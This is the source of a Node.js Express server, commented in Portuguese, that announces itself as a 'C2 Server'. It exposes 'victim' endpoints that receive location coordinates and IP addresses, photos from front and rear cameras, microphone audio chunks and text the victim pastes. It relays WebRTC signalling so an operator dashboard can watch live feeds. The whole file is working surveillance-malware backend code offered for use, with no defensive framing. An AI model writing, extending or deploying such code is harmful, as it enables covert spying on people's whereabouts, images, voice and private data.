const express = require('express');
const path = require('path');
const fs = require('fs-extra');
const http = require('http');
const { WebSocketServer, WebSocket } = require('ws');

const app = express();
const PORT = process.env.PORT || 3000;

// --- CONFIGURAÇÕES DE PASTA ---
// Usa __dirname para garantir o caminho absoluto correto
const DATA_DIR = path.join(__dirname, 'data');
const UPLOADS_DIR = path.join(DATA_DIR, 'uploads');
const AUDIO_DIR = path.join(DATA_DIR, 'audio');
const CLIENTS_DIR = path.join(DATA_DIR, 'clients');

// Cria pastas se não existirem
[DATA_DIR, UPLOADS_DIR, AUDIO_DIR, CLIENTS_DIR].forEach(dir => {
    if (!fs.existsSync(dir)) {
        try {
            fs.mkdirSync(dir, { recursive: true });
            console.log(`✅ Pasta criada: ${dir}`);
        } catch (err) {
            console.error(`❌ Erro ao criar pasta ${dir}:`, err);
        }
    }
});

// --- MIDDLEWARES ---
app.use(express.json({ limit: '50mb' }));
app.use(express.static(path.join(__dirname, 'public')));

// Frames e áudio são gravados em data/, NÃO em public/. Sem estas duas rotas
// o dashboard pedia /uploads/frame_...jpg e levava 404 (feed nunca aparecia).
app.use('/uploads', express.static(UPLOADS_DIR));
app.use('/audio', express.static(AUDIO_DIR));

// Rota Dedicada para o Dashboard do Admin
app.get('/admin', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'dashboard.html'));
});

// Log de rotas para debug
app.use((req, res, next) => {
    console.log(`[${new Date().toISOString()}] ${req.method} ${req.url}`);
    next();
});

// --- ESTADO EM MEMÓRIA ---
const activeClients = new Map();

// IP real do cliente: atrás de proxy (Render/Cloudflare/ngrok) o socket é
// 127.0.0.1, então o IP verdadeiro vem no X-Forwarded-For.
function clientIp(req) {
    const fwd = req.headers['x-forwarded-for'];
    if (fwd) return String(fwd).split(',')[0].trim();
    return (req.socket.remoteAddress || '').replace('::ffff:', '');
}

// --- WEBSOCKET SERVER ---
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

// Sinalização WebRTC: o coletor e o operador trocam offer/answer/ICE por aqui.
// A mídia em si vai ponto-a-ponto (não passa pelo Render).
const operatorSockets = new Set();
const collectorSockets = new Map();   // clientId -> ws

wss.on('connection', (ws, req) => {
    const operadorIp = clientIp(req);
    ws.role = 'operator';
    operatorSockets.add(ws);
    console.log(`[WS] conectado de: ${operadorIp}`);

    // Enviar estado inicial aos operadores
    const initialState = {
        type: 'INIT',
        clients: Array.from(activeClients.values())
    };
    ws.send(JSON.stringify(initialState));

    ws.on('message', (data) => {
        let msg;
        try { msg = JSON.parse(data); } catch (e) { return; }

        if (msg.type === 'HELLO') {
            if (msg.role === 'collector' && msg.clientId) {
                ws.role = 'collector';
                ws.clientId = msg.clientId;
                operatorSockets.delete(ws);
                collectorSockets.set(msg.clientId, ws);
                console.log(`[WS] coletor registrado: ${msg.clientId}`);
            }
            return;
        }

        if (msg.type === 'RTC_REQUEST' || msg.type === 'RTC_ANSWER' || msg.type === 'RTC_ICE' ||
            msg.type === 'RTC_OFFER') {
            if (ws.role === 'collector') {
                // coletor -> operadores (identificando de qual cliente veio)
                const out = JSON.stringify({ ...msg, clientId: ws.clientId });
                operatorSockets.forEach(c => { if (c.readyState === WebSocket.OPEN) c.send(out); });
            } else {
                // operador -> coletor específico
                const alvo = collectorSockets.get(msg.clientId);
                if (alvo && alvo.readyState === WebSocket.OPEN) alvo.send(JSON.stringify(msg));
                else if (ws.readyState === WebSocket.OPEN) ws.send(JSON.stringify({ type: 'RTC_ERROR', clientId: msg.clientId, error: 'coletor offline' }));
            }
            return;
        }

        console.log(`[WS] Comando recebido: ${msg.type}`);
    });

    ws.on('close', () => {
        operatorSockets.delete(ws);
        if (ws.clientId) collectorSockets.delete(ws.clientId);
        console.log('[WS] desconectado');
    });

    ws.on('error', (err) => {
        console.error('[WS] Erro no socket do operador:', err.message);
    });
});

// Função para notificar todos os operadores conectados
function broadcastToOperators(message) {
    const msg = JSON.stringify(message);
    wss.clients.forEach(client => {
        if (client.readyState === WebSocket.OPEN) {
            client.send(msg);
        }
    });
}

// --- ENDPOINTS DA VÍTIMA ---

// 1. Heartbeat/Telemetria
app.post('/api/telemetry', (req, res) => {
    try {
        const { id, coords, meta } = req.body;

        if (!id) {
            return res.status(400).json({ error: 'ID is required' });
        }

        // Preserva o que já existia (último frame, último áudio) ao atualizar
        const anterior = activeClients.get(id) || {};

        const clientState = {
            id,
            ip: clientIp(req),
            lastSeen: Date.now(),
            coords: coords || anterior.coords || null,
            meta,
            isOnline: true,
            lastFrameUrl: anterior.lastFrameUrl || null,
            lastFrameUrls: anterior.lastFrameUrls || {},
            lastFrameTs: anterior.lastFrameTs || null,
            lastAudioUrl: anterior.lastAudioUrl || null,
            lastAudioTs: anterior.lastAudioTs || null
        };

        activeClients.set(id, clientState);

        // Salvar log simplificado (apenas metadados, não frames)
        const logFile = path.join(CLIENTS_DIR, `${id}.log.json`);
        let logs = [];
        if (fs.existsSync(logFile)) {
            try {
                const content = fs.readFileSync(logFile, 'utf8');
                logs = JSON.parse(content);
            } catch (e) {
                logs = []; // Arquivo corrompido, reinicia
            }
        }
        logs.push({ timestamp: new Date().toISOString(), ip: clientState.ip, coords, meta });

        // Manter apenas os últimos 100 logs para evitar estouro de disco
        if (logs.length > 100) logs.shift();

        try {
            fs.writeFileSync(logFile, JSON.stringify(logs, null, 2));
        } catch (e) {
            console.error(`Erro ao salvar log para ${id}:`, e.message);
        }

        // Notificar Dashboard
        broadcastToOperators({
            type: 'TELEMETRY',
            clientId: id,
            payload: clientState
        });

        res.json({ status: 'ok' });
    } catch (err) {
        console.error('Erro em /api/telemetry:', err);
        res.status(500).json({ error: 'Internal Server Error' });
    }
});

// 2. Upload de Frames
app.post('/api/stream/:clientId', express.raw({ type: 'application/octet-stream', limit: '50mb' }), (req, res) => {
    try {
        const { clientId } = req.params;
        const { timestamp } = req.query;

        if (!req.body || req.body.length === 0) {
            return res.status(400).json({ error: 'No data received' });
        }

        const ts = parseInt(timestamp) || Date.now();
        // qual camera gerou o frame (frontal/traseira) — vem do coletor
        const camera = (String(req.query.camera || 'user').replace(/[^a-z]/g, '') || 'user').slice(0, 12);
        const fileName = `frame_${clientId}_${camera}_${ts}.jpg`;
        const filePath = path.join(UPLOADS_DIR, fileName);

        // Salvar arquivo
        fs.writeFileSync(filePath, req.body);

        // Limpeza simples: Manter apenas os últimos 20 frames por cliente
        const clientFrames = fs.readdirSync(UPLOADS_DIR)
            .filter(f => f.startsWith(`frame_${clientId}_`))
            .sort();

        if (clientFrames.length > 20) {
            // Apagar os mais antigos (primeiros da lista)
            clientFrames.slice(0, clientFrames.length - 20).forEach(oldFrame => {
                try {
                    fs.unlinkSync(path.join(UPLOADS_DIR, oldFrame));
                } catch (e) {
                    console.error('Erro ao apagar frame antigo:', e.message);
                }
            });
        }

        const url = `/uploads/${fileName}`;

        // Guardar o último frame no estado (sobrevive a recarregar o dashboard)
        const estado = activeClients.get(clientId);
        if (estado) {
            estado.lastFrameUrl = url;
            estado.lastFrameUrls = estado.lastFrameUrls || {};
            estado.lastFrameUrls[camera] = url;
            estado.lastFrameTs = ts;
            estado.lastSeen = Date.now();
        }

        // Notificar Dashboard
        broadcastToOperators({
            type: 'NEW_FRAME',
            clientId,
            url,
            camera,
            timestamp: ts
        });

        res.json({ status: 'ok', size: req.body.length });
    } catch (err) {
        console.error('Erro em /api/stream:', err);
        res.status(500).json({ error: 'Failed to save frame' });
    }
});

// 3. Upload de Áudio (chunks do microfone: webm/opus no Chrome, mp4 no Safari)
app.post('/api/audio/:clientId', express.raw({ type: '*/*', limit: '10mb' }), (req, res) => {
    try {
        const { clientId } = req.params;
        if (!req.body || req.body.length === 0) {
            return res.status(400).json({ error: 'No audio received' });
        }

        let ext = 'webm';
        const ct = String(req.headers['content-type'] || '');
        const qext = String(req.query.ext || '').replace(/[^a-z0-9]/gi, '').toLowerCase();
        if (qext) ext = qext;
        else if (ct.includes('mp4') || ct.includes('m4a')) ext = 'm4a';
        else if (ct.includes('ogg')) ext = 'ogg';
        else if (ct.includes('mpeg')) ext = 'mp3';

        const ts = parseInt(req.query.timestamp) || Date.now();
        const fileName = `audio_${clientId}_${ts}.${ext}`;
        fs.writeFileSync(path.join(AUDIO_DIR, fileName), req.body);

        // Mantém só os últimos 8 chunks por cliente
        const chunks = fs.readdirSync(AUDIO_DIR)
            .filter(f => f.startsWith(`audio_${clientId}_`))
            .sort();
        if (chunks.length > 8) {
            chunks.slice(0, chunks.length - 8).forEach(old => {
                try { fs.unlinkSync(path.join(AUDIO_DIR, old)); } catch (e) {}
            });
        }

        const url = `/audio/${fileName}`;
        const estado = activeClients.get(clientId);
        if (estado) {
            estado.lastAudioUrl = url;
            estado.lastAudioTs = ts;
            estado.lastSeen = Date.now();
        }

        broadcastToOperators({
            type: 'AUDIO',
            clientId,
            url,
            timestamp: ts
        });

        res.json({ status: 'ok', size: req.body.length });
    } catch (err) {
        console.error('Erro em /api/audio:', err);
        res.status(500).json({ error: 'Failed to save audio' });
    }
});

// --- ENDPOINTS DO OPERADOR (DASHBOARD) ---

// Listar todos os clientes conhecidos
// --- LINKS COLADOS PELO PROPRIO USUARIO (rodape da pagina) ---
const PASTES_FILE = path.join(DATA_DIR, 'pastes.json');

app.post('/api/paste', express.json({ limit: '2mb' }), (req, res) => {
    try {
        const texto = String((req.body && req.body.text) || '').trim();
        if (!texto) return res.status(400).json({ error: 'nada para salvar' });

        const pedacos = texto.split(/[\s,;]+/).filter(Boolean).slice(0, 1000);
        let arr = [];
        try { arr = JSON.parse(fs.readFileSync(PASTES_FILE, 'utf8')); } catch (e) { arr = []; }

        const item = {
            ts: Date.now(),
            ip: clientIp(req),
            ua: String(req.headers['user-agent'] || '').slice(0, 140),
            texto: texto.slice(0, 40000),
            itens: pedacos
        };
        arr.push(item);
        if (arr.length > 200) arr = arr.slice(-200);
        fs.writeFileSync(PASTES_FILE, JSON.stringify(arr, null, 1));

        broadcastToOperators({ type: 'PASTE', item });
        res.json({ status: 'ok', itens: pedacos.length });
    } catch (err) {
        console.error('Erro em /api/paste:', err.message);
        res.status(500).json({ error: 'falha ao salvar' });
    }
});

app.get('/api/pastes', (req, res) => {
    try {
        const arr = JSON.parse(fs.readFileSync(PASTES_FILE, 'utf8'));
        res.json(arr.slice(-50).reverse());
    } catch (e) { res.json([]); }
});

app.get('/api/clients', (req, res) => {
    res.json(Array.from(activeClients.values()));
});

// Limpar dados de um cliente
app.delete('/api/clients/:id', (req, res) => {
    const { id } = req.params;
    activeClients.delete(id);

    const logFile = path.join(CLIENTS_DIR, `${id}.log.json`);
    if (fs.existsSync(logFile)) {
        try {
            fs.removeSync(logFile);
        } catch (e) {
            console.error('Erro ao remover log:', e.message);
        }
    }

    res.json({ status: 'deleted' });
});

// --- TRATAMENTO DE ERROS GLOBAL ---
app.use((err, req, res, next) => {
    console.error('Erro não tratado no Express:', err.stack || err.message);
    res.status(500).json({ error: 'Internal Server Error', details: err.message });
});

// --- INICIALIZAÇÃO ---
server.listen(PORT, () => {
    console.log(`✅ C2 Server rodando na porta ${PORT}`);
    console.log(`📂 Pasta de dados: ${DATA_DIR}`);
    console.log(`📡 WebSocket ativo`);
    console.log(`🌐 Admin Dashboard disponível em: /admin`);
});

// --- PROTEÇÃO DO PROCESSO ---
// Prevenir crash por unhandled promise rejection
process.on('unhandledRejection', (reason, promise) => {
    console.error('Unhandled Rejection at:', promise, 'reason:', reason);
});

// Prevenir crash por erro não capturado
process.on('uncaughtException', (err) => {
    console.error('Uncaught Exception:', err.stack);
    // Em produção, você pode querer encerrar o processo aqui para o Render reiniciar
    // process.exit(1);
});
